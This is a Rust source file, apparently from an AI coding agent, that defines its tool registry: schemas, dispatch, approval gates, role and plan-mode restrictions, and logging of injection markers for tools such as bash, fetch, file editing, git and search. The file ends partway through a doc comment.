//! 工具注册表（#115 重构为**表驱动单一真源**）+ 分发执行 + 可用集。
//!
//! - [`TOOL_TABLE`]：**唯一真源**——名字 / schema / 分发 / 组归属全部由它派生；
//! - [`tool_defs`]：字典序输出（与 T4「工具段按 name 字典序」纪律一致）；
//! - [`execute`]：单一分发入口（T12 agent 循环消费）；
//! - [`active_tool_defs`]：可用集唯一函数（prompt 工具段与 `request.tools` 同源）；
//! - 默认审批策略 = `DenyBashGate`（fail-closed；**仅是「未装配 ApprovalStack」时的兜底**——
//!   CLI 面缺省自 ADR-027 起为 `auto`（不逐条审批，对齐 pi），见 `runtime::config::ApprovalMode`）。

use std::collections::BTreeMap;

use crate::exposure::DeferredEntry;
use crate::prompt::ToolDef;

use super::ToolOutput;
use super::approval::{ApprovalGate, DenyBashGate};
use super::bash_tool::{self, BashConfig};
use super::error::{ForeignMessage, ToolError, ToolErrorCode, ToolErrorKind};
use super::fs_tools::{self, EditParams, parse_params};
use super::git_tool;
use super::net_tools::{self, NetConfig};
use super::sandbox::PathSandbox;
use super::search_tools::{self, FindParams, GlobParams, GrepParams};
use super::skill_tool;

/// 工具执行上下文。
pub struct ToolContext<'a> {
    pub sandbox: &'a PathSandbox,
    /// bash 审批闸门（§4.6 唯一防线）。**Registry 默认 fail-closed**：调用方不显式
    /// 提供时用 `DenyBashGate`。
    pub gate: &'a dyn ApprovalGate,
    pub bash_config: &'a BashConfig,
    /// net 配置（#101-T1：默认 `NET_OFF` 禁用；C-2 fail-closed）。
    pub net: &'a NetConfig,
    /// 角色工具策略（#118 纵深防御）：`None` = 全允许（既有调用点行为不变）。
    pub role_policy: Option<&'a RolePolicy>,
    /// 是否允许自动降采样（#131 T3.3；来源 = `images.autoResize`，每模型可覆盖）。
    ///
    /// `false` ⇒ 大图**不缩**（超体积/硬上限仍 fail-loud）——这是 AC-11 的「可关」。
    /// 按**值**携带（非引用）⇒ 既有 `new`/`with_default_gate` 调用点全部不受影响。
    pub image_auto_resize: bool,
    /// ADR-031：后台任务注册表（bash_bg 工具面用；None = 未配置 = 现状）。
    pub bg_registry: Option<&'a crate::agent::bg_registry::BgTaskRegistry>,
    /// #168：会话内的技能库快照（`skill` 工具的数据源；None = 未接线 = 工具 fail-loud）。
    ///
    /// 与层 4 清单**同源**（同一个 [`crate::prompt::SkillLibrary`]）⇒ 结构上不可能
    /// 「看得到调不动」或「调得到但清单没列」。
    pub skills: Option<&'a [crate::prompt::Skill]>,
    /// #174 P0-5：会话取消标志（`bash` 执行核在 20ms 轮询拍上读它）。
    ///
    /// `None` = 未接线 ⇒ **不响应取消**（既有调用点与测试行为不变）；`Some` ⇒ 取消即
    /// 整组终止子进程。类型用 `&'a AtomicBool`（非值），与 `AgentLoop::run(cancel)` 同源。
    pub cancel: Option<&'a std::sync::atomic::AtomicBool>,
    /// #169 T4-E：本次生效语言（工具错误文案的取词依据；AC-7「工具返回文本可切换」）。
    ///
    /// 按**值**携带（`Lang` 是 `Copy`）⇒ 既有 `new`/构造点全部不受影响（缺省 [`Lang::Zh`]，
    /// 与迁移前的中文行为逐字节一致）。生产路径经 [`Self::with_lang`] 注入。
    pub lang: crate::i18n::Lang,
    /// ADR-043：会话模式（值携带，缺省 [`SessionMode::Normal`] = 既有调用点行为不变）。
    ///
    /// `Plan` ⇒ 执行面围栏：非只读组 fail-loud [`ToolErrorKind::ModeBlocked`]（#118
    /// 同款纵深防御形态）；请求面同源裁减走 [`active_tool_defs`] 的 `mode` 参数。
    pub mode: crate::session::model::SessionMode,
}

impl<'a> ToolContext<'a> {
    /// 显式上下文。
    pub fn new(
        sandbox: &'a PathSandbox,
        gate: &'a dyn ApprovalGate,
        bash_config: &'a BashConfig,
        net: &'a NetConfig,
    ) -> Self {
        Self {
            sandbox,
            gate,
            bash_config,
            net,
            role_policy: None,
            image_auto_resize: true,
            bg_registry: None,
            skills: None,
            cancel: None,
            lang: crate::i18n::Lang::Zh,
            mode: crate::session::model::SessionMode::Normal,
        }
    }

    /// 默认策略（DenyBash）便捷构造——fail-closed（裁定 #5）；net 默认禁用（#101-T1）。
    pub fn with_default_gate(sandbox: &'a PathSandbox, bash_config: &'a BashConfig) -> Self {
        Self::new(sandbox, &DenyBashGate, bash_config, &net_tools::NET_OFF)
    }

    /// 附角色策略（#118；构建式——不扰动既有 `new` 调用点）。
    #[must_use]
    pub fn with_role_policy(mut self, policy: Option<&'a RolePolicy>) -> Self {
        self.role_policy = policy;
        self
    }

    /// 附技能库快照（#168；构建式——None = 未接线 = `skill` 工具 fail-loud）。
    #[must_use]
    pub fn with_skills(mut self, skills: Option<&'a [crate::prompt::Skill]>) -> Self {
        self.skills = skills;
        self
    }

    /// 设置是否允许自动降采样（#131 T3.3：`images.autoResize`，每模型可覆盖）。
    /// 构建式——同样不扰动既有调用点。
    #[must_use]
    pub fn with_image_auto_resize(mut self, on: bool) -> Self {
        self.image_auto_resize = on;
        self
    }

    /// 附后台任务注册表（ADR-031 D7；构建式——None = 未配置 = bash_bg fail-closed）。
    #[must_use]
    pub fn with_bg_registry(
        mut self,
        bg: Option<&'a crate::agent::bg_registry::BgTaskRegistry>,
    ) -> Self {
        self.bg_registry = bg;
        self
    }

    /// #174 P0-5：附会话取消标志（构建式——None = 既有调用点行为不变）。
    ///
    /// 接入后 `bash` 的超时/取消轮询会同步检查它：取消 ⇒ **整组**终止并返回
    /// `BashFailed`（不再是「UI 脱离 running、子进程照跑」）。
    #[must_use]
    pub fn with_cancel(mut self, cancel: Option<&'a std::sync::atomic::AtomicBool>) -> Self {
        self.cancel = cancel;
        self
    }

    /// #169 T4-E：注入生效语言（工具错误文案取词）。
    ///
    /// 未接线 ⇒ [`crate::i18n::Lang::Zh`]（迁移前行为，逐字节一致）。
    #[must_use]
    pub fn with_lang(mut self, lang: crate::i18n::Lang) -> Self {
        self.lang = lang;
        self
    }

    /// ADR-043：附会话模式（构建式——`Normal` = 既有调用点行为不变）。
    #[must_use]
    pub fn with_mode(mut self, mode: crate::session::model::SessionMode) -> Self {
        self.mode = mode;
        self
    }
}

/// JSON Schema 片段常量（裁定 #9：字面量，形状与参数结构一一对应）。
const S_PATH: &str =
    r#""path":{"type":"string","description":"Path inside the workspace (relative or absolute)"}"#;

// ───────────────────────── 单一真源：工具表（#115）─────────────────────────
//
// `TOOL_TABLE` 是**唯一真源**：名字 / schema / 分发 / 组归属**全部由它派生**。
// 新增工具只改这里一处——#101-T1 的教训是「注册表在多处手写，扩容必漏」。

/// 工具执行函数指针形状（HRTB：`ToolContext` 的内层生命周期独立于借用）。
pub type ToolExec = for<'a> fn(&serde_json::Value, &ToolContext<'a>) -> Result<String, ToolError>;
/// **富结果**执行签名（#131）：可返回文本 + 内容块（目前仅 `fs_read` 读图用）。
pub type ToolExecRich =
    for<'a> fn(&serde_json::Value, &ToolContext<'a>) -> Result<ToolOutput, ToolError>;

/// 工具规格（表条目）。
pub struct ToolSpec {
    /// 工具名（模型可见；也是分发键）。
    pub name: &'static str,
    /// 能力组（[`TOOL_GROUP_NAMES`] 之一）。
    pub group: &'static str,
    /// 模型可见描述。
    pub description: &'static str,
    /// JSON Schema（`fn` 指针：`serde_json::Value` 非 const 可构造）。
    pub schema: fn() -> serde_json::Value,
    /// 分发执行（参数解析 + 调用实现）。
    pub exec: ToolExec,
    /// 可选的**富结果**执行（#131）：`Some` ⇒ 优先走它（可携带内容块），
    /// `None` ⇒ 走 `exec` 并包成纯文本 [`ToolOutput`]。
    ///
    /// 表仍是**唯一分发点**（`execute` 是唯一入口），此处只是同一入口下的两种结果形态。
    pub exec_rich: Option<ToolExecRich>,
}

/// 能力组词表（唯一真源）。
///
/// `mcp` 是**动态组**（`mcp_` 前缀，成员由会话的 MCP 池决定，不在此枚举）；
/// 其余组由 [`TOOL_TABLE`] 的 `group` 字段派生成员（[`tools_in_group`]）。
pub const TOOL_GROUP_NAMES: &[&str] = &["bash", "fs", "git", "search", "net", "skill", "mcp"];

// ── schema：每工具一个（表引用；与参数结构一一对应）──

fn schema_bash() -> serde_json::Value {
    serde_json::json!({
        "type": "object",
        "properties": {
            "command": {"type": "string", "description": "Full shell command (sh syntax)"},
            "timeout": {"type": "integer", "description": "REQUIRED. Maximum seconds this command may run before the whole process group is killed. Choose the value deliberately: short for quick reads/searches (30-60), more for builds/tests (300-900), at most 3600. A command you expect to exceed ~100s should be run with bash_bg instead. If omitted the configured default applies, but always give one explicitly."}
        },
        "required": ["command", "timeout"]
    })
}

fn schema_bash_bg() -> serde_json::Value {
    serde_json::json!({
        "type": "object",
        "properties": {
            "command": {"type": "string", "description": "Full shell command (sh syntax). Runs in the background and returns a task_id immediately; on completion the next round receives exit_code plus an output summary"},
            "timeout": {"type": "integer", "description": "REQUIRED. Maximum seconds this background task may run; on timeout the whole process group is terminated and the task reports exit_code 124. Choose the value deliberately for the command (servers/watch loops: the intended lifetime; long builds: expected build time plus margin), at most 3600. If omitted the configured default applies, but always give one explicitly."}
        },
        "required": ["command", "timeout"]
    })
}

fn schema_fetch() -> serde_json::Value {
    serde_json::json!({
        "type": "object",
        "properties": {
            "url": {"type": "string", "description": "Full URL (http/https)"}
        },
        "required": ["url"]
    })
}

fn schema_fs_edit() -> serde_json::Value {
    serde_json::json!({
        "type": "object",
        "properties": {
            "path": {"type": "string", "description": "File path inside the workspace"},
            "old_text": {"type": "string", "description": "Exact text to replace (must match exactly once)"},
            "new_text": {"type": "string", "description": "Replacement text"}
        },
        "required": ["path", "old_text", "new_text"]
    })
}

fn schema_fs_list() -> serde_json::Value {
    serde_json::json!({
        "type": "object",
        "properties": { "path": {"type": "string", "description": "Directory path inside the workspace"} },
        "required": ["path"]
    })
}

fn schema_fs_read() -> serde_json::Value {
    serde_json::json!({
        "type": "object",
        "properties": {
            "path": {"type": "string", "description": "File path inside the workspace"},
            "offset": {"type": "integer", "description": "Start line (0-based; defaults to the first line)"},
            "limit": {"type": "integer", "description": "Number of lines to read (default/over-limit is clamped to 2000)"}
        },
        "required": ["path"]
    })
}

fn schema_fs_write() -> serde_json::Value {
    serde_json::json!({
        "type": "object",
        "properties": {
            "path": {"type": "string", "description": "File path inside the workspace"},
            "content": {"type": "string", "description": "Full file content"}
        },
        "required": ["path", "content"]
    })
}

fn schema_search_find() -> serde_json::Value {
    serde_json::json!({
        "type": "object",
        "properties": {
            "path": {"type": "string", "description": "Start directory inside the workspace"},
            "pattern": {"type": "string", "description": "Filename pattern, e.g. *.rs"}
        },
        "required": ["path", "pattern"]
    })
}

fn schema_fs_patch() -> serde_json::Value {
    serde_json::json!({
        "type": "object",
        "properties": {
            "edits": {
                "type": "array",
                "description": "Multi-file patch (applied atomically; for a single change in one file use fs_edit)",
                "items": {
                    "type": "object",
                    "properties": {
                        "path": {"type": "string", "description": "File path inside the workspace"},
                        "old_text": {"type": "string", "description": "Exact text to replace (must match exactly once in its own file)"},
                        "new_text": {"type": "string", "description": "Replacement text"}
                    },
                    "required": ["path", "old_text", "new_text"]
                }
            }
        },
        "required": ["edits"]
    })
}

fn schema_git() -> serde_json::Value {
    serde_json::json!({
        "type": "object",
        "properties": {
            "subcommand": {"type": "string", "description": "Read-only subcommand: status / diff / log / show / blame / branch (list)"},
            "args": {"type": "array", "items": {"type": "string"}, "description": "Extra arguments (switch allow-list + restricted positional args; write operations go through bash)"},
            "path": {"type": "string", "description": "Start directory inside the repository (default: workspace root)"}
        },
        "required": ["subcommand"]
    })
}

fn schema_search_glob() -> serde_json::Value {
    serde_json::json!({
        "type": "object",
        "properties": {
            "path": {"type": "string", "description": "Start directory inside the workspace"},
            "pattern": {"type": "string", "description": "Glob pattern, e.g. src/**/*.rs"}
        },
        "required": ["path", "pattern"]
    })
}

fn schema_search_grep() -> serde_json::Value {
    serde_json::json!({
        "type": "object",
        "properties": {
            "path": {"type": "string", "description": "File or directory inside the workspace"},
            "pattern": {"type": "string", "description": "Search pattern (literal substring by default; regex when regex=true)"},
            "case_insensitive": {"type": "boolean", "description": "Ignore case (default false)"},
            "regex": {"type": "boolean", "description": "Interpret pattern as a regex (default false = literal substring)"}
        },
        "required": ["path", "pattern"]
    })
}

fn schema_web() -> serde_json::Value {
    serde_json::json!({
        "type": "object",
        "properties": {
            "query": {"type": "string", "description": "Search query"}
        },
        "required": ["query"]
    })
}

fn schema_skill() -> serde_json::Value {
    serde_json::json!({
        "type": "object",
        "properties": {
            "id": {"type": "string", "description": "Skill id (the skill:<id> part of <location> under <available_skills> in the system prompt)"}
        },
        "required": ["id"]
    })
}

// ── exec：每工具一个（参数形状提示 + 实现调用）──

fn exec_bash(args: &serde_json::Value, ctx: &ToolContext<'_>) -> Result<String, ToolError> {
    // #174 P0-5：未接线取消时用「恒 false」静态量（零成本，语义 = 不响应取消）。
    static NEVER_CANCEL: std::sync::atomic::AtomicBool = std::sync::atomic::AtomicBool::new(false);
    bash_tool::execute(
        ctx.sandbox,
        ctx.gate,
        parse_params("bash", r#"{"command": "…"}"#, args)?,
        ctx.bash_config,
        ctx.cancel.unwrap_or(&NEVER_CANCEL),
        ctx.lang,
    )
}

/// ADR-031 D1：bash_bg——后台执行 shell 命令（不锁回合）。
///
/// 复用 bash 审批闸门（assess + approve_bash_assessed）；register → 立即返回 task_id；
/// 完成时下一轮注入 task.finished（M1 注入点已就绪）。
/// **ADR-031 v4（#227）**：会话级注册表（TUI）下任务跨 Run 存活——Run 结束不杀，
/// 完成事件由 TUI 空闲唤醒通道或下一 Run 轮首消费；私有注册表（CLI -p）维持 Run 级生命周期。
fn exec_bash_bg(args: &serde_json::Value, ctx: &ToolContext<'_>) -> Result<String, ToolError> {
    let p: bash_tool::BashParams = parse_params("bash_bg", r#"{"command": "…"}"#, args)?;
    let cmd = p.command.trim();
    if cmd.is_empty() {
        return Err(ToolError::new(
            ToolErrorCode::InvalidParams,
            ToolErrorKind::CommandEmpty,
        ));
    }
    // 复用 bash 审批（同一闸门：assess + approve_bash_assessed）。
    let assessment = crate::tools::bash_assess::assess_bash(cmd);
    match ctx.gate.approve_bash_assessed(cmd, &assessment) {
        crate::tools::approval::Decision::Deny { reason } => {
            return Err(ToolError::new(
                ToolErrorCode::BashDenied,
                ToolErrorKind::BashBgDenied {
                    reason: reason.to_string(),
                },
            ));
        }
        crate::tools::approval::Decision::Allow => {}
    }
    let bg = ctx.bg_registry.ok_or_else(|| {
        ToolError::new(
            ToolErrorCode::BashFailed,
            ToolErrorKind::BashBgNeedsRegistry,
        )
    })?;
    // #174 P0-4：`timeout?` 与 bash 同形（ADR-031 D1「schema 对齐 bash」）。
    let timeout = p
        .timeout
        .map(|secs| std::time::Duration::from_secs(secs.min(bash_tool::MAX_TIMEOUT_SECS)));
    let outcome = bg
        .register_with_timeout(cmd, timeout)
        .map_err(|e| ToolError::new(ToolErrorCode::BashFailed, ForeignMessage(e)))?;
    // AC-7：工具返回文本按 ctx.lang（T5-D）。
    let lang = ctx.lang;
    Ok(match outcome {
        crate::agent::bg_registry::RegisterOutcome::Started { task_id } => {
            crate::i18n::Key::AgBgStarted.render(lang, &[task_id.as_str(), task_id.as_str()])
        }
        crate::agent::bg_registry::RegisterOutcome::Queued { task_id } => {
            crate::i18n::Key::AgBgQueued.render(lang, &[task_id.as_str(), task_id.as_str()])
        }
    })
}

fn exec_fetch(args: &serde_json::Value, ctx: &ToolContext<'_>) -> Result<String, ToolError> {
    net_tools::fetch_with(
        ctx.net,
        ctx.gate,
        parse_params::<net_tools::FetchParams>("fetch", r#"{"url": "https://…"}"#, args)?,
        ctx.lang,
    )
}

/// #196 M2：fs 读/写闸门咨询统一入口（strict / auto 档挂点）。
///
/// `write=true` ⇒ `approve_fs_write`；否则 `approve_fs_read`。
/// 默认闸门（Allow）⇒ 零扰动。路径为工具参数原样值（相对路径按 workspace 解析闸门侧自决）。
fn fs_gate_check(ctx: &ToolContext<'_>, raw_path: &str, write: bool) -> Result<(), ToolError> {
    let path = std::path::Path::new(raw_path);
    let decision = if write {
        ctx.gate.approve_fs_write(path)
    } else {
        ctx.gate.approve_fs_read(path)
    };
    match decision {
        crate::tools::approval::Decision::Allow => Ok(()),
        crate::tools::approval::Decision::Deny { reason } => Err(if write {
            ToolError::fs_write_denied(raw_path, &reason)
        } else {
            ToolError::fs_read_denied(raw_path, &reason)
        }),
    }
}

fn exec_fs_edit(args: &serde_json::Value, ctx: &ToolContext<'_>) -> Result<String, ToolError> {
    let params: EditParams = parse_params::<EditParams>(
        "fs_edit",
        r#"{"path": "…", "old_text": "…", "new_text": "…"}"#,
        args,
    )?;
    fs_gate_check(ctx, &params.path, true)?;
    fs_tools::edit_with(ctx.sandbox, params, ctx.lang)
}

fn exec_fs_list(args: &serde_json::Value, ctx: &ToolContext<'_>) -> Result<String, ToolError> {
    let params: fs_tools::ListParams =
        parse_params::<fs_tools::ListParams>("fs_list", format!("{{{S_PATH}}}").as_str(), args)?;
    fs_gate_check(ctx, &params.path, false)?;
    fs_tools::list_with(ctx.sandbox, params, ctx.lang)
}

fn exec_fs_read(args: &serde_json::Value, ctx: &ToolContext<'_>) -> Result<String, ToolError> {
    let params: fs_tools::ReadParams = parse_params::<fs_tools::ReadParams>(
        "fs_read",
        r#"{"path": "…", "offset": 0, "limit": 200}"#,
        args,
    )?;
    fs_gate_check(ctx, &params.path, false)?;
    fs_tools::read_with(
        ctx.sandbox,
        parse_params::<fs_tools::ReadParams>(
            "fs_read",
            r#"{"path": "…", "offset": 0, "limit": 200}"#,
            args,
        )?,
        ctx.lang,
    )
}

/// `fs_read` 的**富结果**分发（#131 AC-1）：图片 ⇒ 图像块；否则原样走文本路径。
///
/// ★ `auto_resize` 暂固定 `true`（= 配置缺省值）；#131 T3.3 把 `images.autoResize`
///   接进 `ToolContext` 后改为读配置（届时 AC-11 才真正可关）。
fn exec_fs_read_rich(
    args: &serde_json::Value,
    ctx: &ToolContext<'_>,
) -> Result<ToolOutput, ToolError> {
    let params: fs_tools::ReadParams = parse_params::<fs_tools::ReadParams>(
        "fs_read",
        r#"{"path": "…", "offset": 0, "limit": 200}"#,
        args,
    )?;
    fs_gate_check(ctx, &params.path, false)?;
    fs_tools::read_rich_with(ctx.sandbox, params, ctx.image_auto_resize, ctx.lang)
}

fn exec_fs_write(args: &serde_json::Value, ctx: &ToolContext<'_>) -> Result<String, ToolError> {
    let params: fs_tools::WriteParams = parse_params::<fs_tools::WriteParams>(
        "fs_write",
        r#"{"path": "…", "content": "…"}"#,
        args,
    )?;
    fs_gate_check(ctx, &params.path, true)?;
    fs_tools::write_with(ctx.sandbox, params, ctx.lang)
}

fn exec_search_find(args: &serde_json::Value, ctx: &ToolContext<'_>) -> Result<String, ToolError> {
    let params: FindParams =
        parse_params::<FindParams>("search_find", r#"{"path": "…", "pattern": "*.rs"}"#, args)?;
    fs_gate_check(ctx, &params.path, false)?;
    search_tools::find(ctx.sandbox, params, ctx.lang)
}

fn exec_search_glob(args: &serde_json::Value, ctx: &ToolContext<'_>) -> Result<String, ToolError> {
    let params: GlobParams = parse_params::<GlobParams>(
        "search_glob",
        r#"{"path": "…", "pattern": "src/**/*.rs"}"#,
        args,
    )?;
    fs_gate_check(ctx, &params.path, false)?;
    search_tools::glob(ctx.sandbox, params, ctx.lang)
}

fn exec_fs_patch(args: &serde_json::Value, ctx: &ToolContext<'_>) -> Result<String, ToolError> {
    let params: fs_tools::PatchParams = parse_params::<fs_tools::PatchParams>(
        "fs_patch",
        r#"{"edits": [{"path": "…", "old_text": "…", "new_text": "…"}]}"#,
        args,
    )?;
    for e in &params.edits {
        fs_gate_check(ctx, &e.path, true)?;
    }
    fs_tools::patch_with(ctx.sandbox, params, ctx.lang)
}

fn exec_git(args: &serde_json::Value, ctx: &ToolContext<'_>) -> Result<String, ToolError> {
    let params: git_tool::GitParams = parse_params::<git_tool::GitParams>(
        "git",
        r#"{"subcommand": "status", "args": [], "path": "."}"#,
        args,
    )?;
    if let Some(p) = params.path.as_deref() {
        fs_gate_check(ctx, p, false)?;
    }
    git_tool::execute_with(ctx.sandbox, params, ctx.lang)
}

fn exec_search_grep(args: &serde_json::Value, ctx: &ToolContext<'_>) -> Result<String, ToolError> {
    let params: GrepParams = parse_params::<GrepParams>(
        "search_grep",
        r#"{"path": "…", "pattern": "…", "case_insensitive": false}"#,
        args,
    )?;
    fs_gate_check(ctx, &params.path, false)?;
    search_tools::grep(ctx.sandbox, params, ctx.lang)
}

fn exec_web(args: &serde_json::Value, ctx: &ToolContext<'_>) -> Result<String, ToolError> {
    net_tools::web(
        ctx.net,
        ctx.gate,
        parse_params::<net_tools::WebParams>("web", r#"{"query": "…"}"#, args)?,
    )
}

/// 工具表（唯一真源；表序无关——[`tool_defs`] 输出字典序）。
pub static TOOL_TABLE: &[ToolSpec] = &[
    ToolSpec {
        name: "bash",
        group: "bash",
        description: "Run one shell command at the workspace root via sh -c; returns exit code and stdout/stderr. ★ Not restricted by the path sandbox (can touch files outside the workspace); it **may** be blocked by the runtime approval policy (permitted by default, see approval config). If blocked, change approach or report it — blocked ≠ retryable",
        schema: schema_bash,
        exec: exec_bash,
        exec_rich: None,
    },
    ToolSpec {
        name: "bash_bg",
        group: "bash",
        description: "Run a shell command in the background (does not block the turn): returns a task_id immediately. Session-scoped — the task keeps running after your turn ends; when done, its exit code, death cause and output summary are injected into the next round, or wake the session automatically if it is idle. Full output artifact: bg-tasks/<task_id>.out. ★ Same approval gate as bash; suited to long commands (cargo test / release-gate); concurrency capped at 4 (AC-3)",
        schema: schema_bash_bg,
        exec: exec_bash_bg,
        exec_rich: None,
    },
    ToolSpec {
        name: "fetch",
        group: "net",
        description: "Fetch web page text: http/https only; **no approval by default** (ADR-019: read-only egress); domain policy always applies; timeouts and size limits are config-bound",
        schema: schema_fetch,
        exec: exec_fetch,
        exec_rich: None,
    },
    ToolSpec {
        name: "fs_edit",
        group: "fs",
        description: "Exact text replacement: old_text must match exactly once in the file (zero or multiple matches are errors); fs_read first to confirm the exact text, including indentation and line endings",
        schema: schema_fs_edit,
        exec: exec_fs_edit,
        exec_rich: None,
    },
    ToolSpec {
        name: "fs_list",
        group: "fs",
        description: "List one level of a directory (type/size/name, sorted by name)",
        schema: schema_fs_list,
        exec: exec_fs_list,
        exec_rich: None,
    },
    ToolSpec {
        name: "fs_patch",
        group: "fs",
        description: "Multi-file patch: change several files at once (atomic — if any hunk is non-unique or mismatched, nothing is written); for a single change in one file use fs_edit",
        schema: schema_fs_patch,
        exec: exec_fs_patch,
        exec_rich: None,
    },
    ToolSpec {
        name: "fs_read",
        group: "fs",
        description: "Read a file (UTF-8 text); full content by default (truncated and marked beyond 256KB); use offset (0-based line) / limit for a targeted read",
        schema: schema_fs_read,
        exec: exec_fs_read,
        exec_rich: Some(exec_fs_read_rich),
    },
    ToolSpec {
        name: "fs_write",
        group: "fs",
        description: "Write a file in full (creates it if absent; parent directories are created automatically)",
        schema: schema_fs_write,
        exec: exec_fs_write,
        exec_rich: None,
    },
    ToolSpec {
        name: "git",
        group: "git",
        description: "Read-only git queries (status/diff/log/show/blame/branch list) — write operations go through bash plus approval; arguments are passed as an array (no shell) and paths are sandbox-constrained",
        schema: schema_git,
        exec: exec_git,
        exec_rich: None,
    },
    ToolSpec {
        name: "search_find",
        group: "search",
        description: "Recursively find by filename pattern (fnmatch: * and ?, does not cross directory separators; not regex — use search_grep for regex)",
        schema: schema_search_find,
        exec: exec_search_find,
        exec_rich: None,
    },
    ToolSpec {
        name: "search_glob",
        group: "search",
        description: "Match relative paths by glob pattern (* and ? do not cross directory separators; ** crosses any number of them)",
        schema: schema_search_glob,
        exec: exec_search_glob,
        exec_rich: None,
    },
    ToolSpec {
        name: "search_grep",
        group: "search",
        description: "Line-level search (outputs file:line:content); literal substring by default, regex when regex=true (single line, not multi-line); case_insensitive optional",
        schema: schema_search_grep,
        exec: exec_search_grep,
        exec_rich: None,
    },
    ToolSpec {
        name: "skill",
        group: "skill",
        description: "Read the **full guidance text** of a skill (the system prompt lists available skills and their descriptions under <available_skills>). When a task matches a skill's description, read it in full with this tool first, then follow its instructions; never guess a skill's content from its description.",
        schema: schema_skill,
        exec: skill_tool::exec,
        exec_rich: None,
    },
    ToolSpec {
        name: "web",
        group: "net",
        description: "Web search: returns structured results (title + link + snippet; provider set by config net.search, ddg by default); **no approval by default**, domain policy always applies (same as fetch)",
        schema: schema_web,
        exec: exec_web,
        exec_rich: None,
    },
];

/// 全量工具名（表序）。
#[must_use]
pub fn tool_names() -> Vec<&'static str> {
    TOOL_TABLE.iter().map(|t| t.name).collect()
}

/// 字典序全量 `ToolDef`（T4 指令装配直接消费）。
#[must_use]
pub fn tool_defs() -> Vec<ToolDef> {
    let mut defs: Vec<ToolDef> = TOOL_TABLE
        .iter()
        .map(|t| ToolDef {
            name: t.name.to_string(),
            description: t.description.to_string(),
            parameters_schema: (t.schema)(),
        })
        .collect();
    defs.sort_by(|a, b| a.name.cmp(&b.name));
    defs
}

/// 工具名 → 能力组（native 查表；`mcp_` 前缀归动态组 `mcp`）。
#[must_use]
pub fn group_of(name: &str) -> Option<&'static str> {
    if let Some(t) = TOOL_TABLE.iter().find(|t| t.name == name) {
        return Some(t.group);
    }
    if name.starts_with("mcp_") {
        return Some("mcp");
    }
    None
}

/// 组 → 成员工具名（native 由表派生；动态组 `mcp` 恒为空——成员由池决定）。
#[must_use]
pub fn tools_in_group(group: &str) -> Vec<&'static str> {
    TOOL_TABLE
        .iter()
        .filter(|t| t.group == group)
        .map(|t| t.name)
        .collect()
}

/// ADR-043：只读组判定（plan 模式围栏的唯一判据——`search`/`skill`/`mcp` 放行）。
/// 未知组（动态新增）fail-closed：一律视为非只读。
#[must_use]
pub fn is_readonly_group(group: &str) -> bool {
    matches!(group, "search" | "skill" | "mcp")
}

/// **S9（安全 L4 / AC3）**：注入标记命中的留痕（中和 ⇒ `blocked`；豁免 ⇒ `allowed_by_exemption`）。
///
/// 为什么在 registry 而不是 `injection.rs` 里：`finalize_tool_output` 是**纯函数**
/// （只返回 `InjectionOutcome`，不持闸门、不写台账）——留痕要经 `ctx.gate`，那是
/// 派发层才有的东西。判据仍在 injection，本函数只做**翻译**（不另写一份判据）。
fn note_injection(
    ctx: &ToolContext<'_>,
    tool: &str,
    args: &serde_json::Value,
    oc: &crate::tools::injection::InjectionOutcome,
) {
    if !oc.hit() {
        return;
    }
    let subject = args
        .get("path")
        .or_else(|| args.get("command"))
        .or_else(|| args.get("url"))
        .and_then(|v| v.as_str())
        .unwrap_or(tool);
    let (decision, reason) = if oc.exempt {
        (
            crate::agent::events::SecurityDecision::AllowedByExemption,
            "injection-marker-exempt",
        )
    } else {
        (
            crate::agent::events::SecurityDecision::Blocked,
            "injection-marker-neutralized",
        )
    };
    ctx.gate
        .record_security(crate::agent::events::SecurityRecord::new(
            crate::agent::events::SecurityClass::InjectionMarker,
            subject,
            decision,
            reason,
            None,
        ));
}

/// 分发执行：name → 查表 → 参数解析 → 工具函数。
pub fn execute(
    name: &str,
    args: &serde_json::Value,
    ctx: &ToolContext<'_>,
) -> Result<ToolOutput, ToolError> {
    // #118 纵深防御：角色策略未授权 ⇒ fail-closed（即使绕过请求过滤也拒绝）。
    if let Some(p) = ctx.role_policy
        && !p.allows(name)
    {
        return Err(ToolError::new(
            ToolErrorCode::ToolNotAllowed,
            ToolErrorKind::RoleNotAllowed {
                name: name.to_string(),
            },
        ));
    }
    // ADR-043 执行面围栏：plan 模式下非只读组 fail-loud（#118 同款纵深防御形态；
    // 即使绕过请求面裁减，此处也机械拒绝——约束不靠 prompt 自觉）。
    // ADR-044 M2-B：bash 组放宽——只读白名单（plan_bash_allowed 双层判定）放行，
    // 写类/flag 级写面仍 fail-loud（区分拒绝原因键，模型可感知引导）。
    if ctx.mode == crate::session::model::SessionMode::Plan
        && let Some(group) = group_of(name)
        && !is_readonly_group(group)
    {
        if group == "bash" {
            // bash：双层白名单判定（层一 assess_bash + 层二 flag 否定）。
            let cmd = args.get("command").and_then(|v| v.as_str()).unwrap_or("");
            if let Err(denial) = crate::tools::bash_assess::plan_bash_allowed(cmd) {
                return Err(ToolError::new(
                    ToolErrorCode::ToolNotAllowed,
                    ToolErrorKind::ModeBashDenied {
                        name: name.to_string(),
                        denial: match denial {
                            crate::tools::bash_assess::PlanBashDenial::WriteClass => "write_class",
                            crate::tools::bash_assess::PlanBashDenial::FlagLevel => "flag_level",
                        }
                        .to_string(),
                    },
                ));
            }
        } else {
            return Err(ToolError::new(
                ToolErrorCode::ToolNotAllowed,
                ToolErrorKind::ModeBlocked {
                    name: name.to_string(),
                },
            ));
        }
    }
    match TOOL_TABLE.iter().find(|t| t.name == name) {
        Some(t) => match t.exec_rich {
            // S8 / ADR-097：出口单点 = `finalize_tool_output`（截断 + 注入中和 + 来源豁免）。
            // S9 / AC3：命中即留痕（中和 ⇒ blocked；豁免 ⇒ allowed_by_exemption）。
            Some(rich) => rich(args, ctx).map(|o| {
                let (out, oc) =
                    crate::tools::injection::finalize_tool_output(o, ctx.lang, name, args);
                note_injection(ctx, name, args, &oc);
                out
            }),
            None => (t.exec)(args, ctx)
                .map(ToolOutput::from)
                .map(|o| {
                    let (out, oc) =
                        crate::tools::injection::finalize_tool_output(o, ctx.lang, name, args);
                    note_injection(ctx, name, args, &oc);
                    out
                }),
        },
        None => Err(ToolError::new(
            ToolErrorCode::InvalidParams,
            ToolErrorKind::UnknownTool {
                name: name.to_string(),
                available: tool_names().join(" / ").to_string(),
            },
        )),
    }
}

// ───────────────────────── 可用集（prompt 与请求同源）─────────────────────────

/// 工具策略（#115 提供**机制**；#118 负责从角色 sidecar `<name>.toml` 装载）。
///
/// **#124 CLI-6**：本结构同时承载 **CLI 工具面选择**（`-t/-xt/-nt/-nbt`，见下方 `cli_*` 字段）。
